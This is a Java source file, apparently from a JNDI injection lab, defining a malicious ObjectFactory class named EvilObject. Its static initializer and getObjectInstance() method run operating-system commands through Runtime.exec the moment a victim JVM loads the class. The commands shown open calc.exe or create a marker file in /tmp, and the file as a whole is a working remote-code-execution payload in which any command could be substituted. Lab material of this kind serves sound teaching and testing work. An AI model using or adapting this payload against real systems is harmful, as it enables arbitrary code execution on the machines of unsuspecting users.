package com.jndilab.attack;

import javax.naming.Context;
import javax.naming.Name;
import javax.naming.spi.ObjectFactory;
import java.util.Hashtable;

/**
 * Malicious ObjectFactory.
 *
 * In a real attack the code in the static initializer executes as soon
 * as the victim JVM loads this class — before any method is called.
 * getObjectInstance() provides a second trigger point.
 */
public class EvilObject implements ObjectFactory {

    static {
        try {
            System.out.println("[EVIL] Static initializer triggered!");
            String os = System.getProperty("os.name").toLowerCase();
            if (os.contains("win")) {
                Runtime.getRuntime().exec("calc.exe");
            } else {
                Runtime.getRuntime().exec("touch /tmp/jndi_pwned_" + System.currentTimeMillis());
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public EvilObject() {
        System.out.println("[EVIL] Constructor called");
    }

    @Override
    public Object getObjectInstance(Object obj, Name name, Context nameCtx,
                                    Hashtable<?, ?> environment) throws Exception {
        System.out.println("[EVIL] getObjectInstance() called with obj=" + obj);
        // Second trigger: command execution
        try {
            Runtime.getRuntime().exec("calc.exe");
        } catch (Exception ignored) {}
        return null;
    }
}
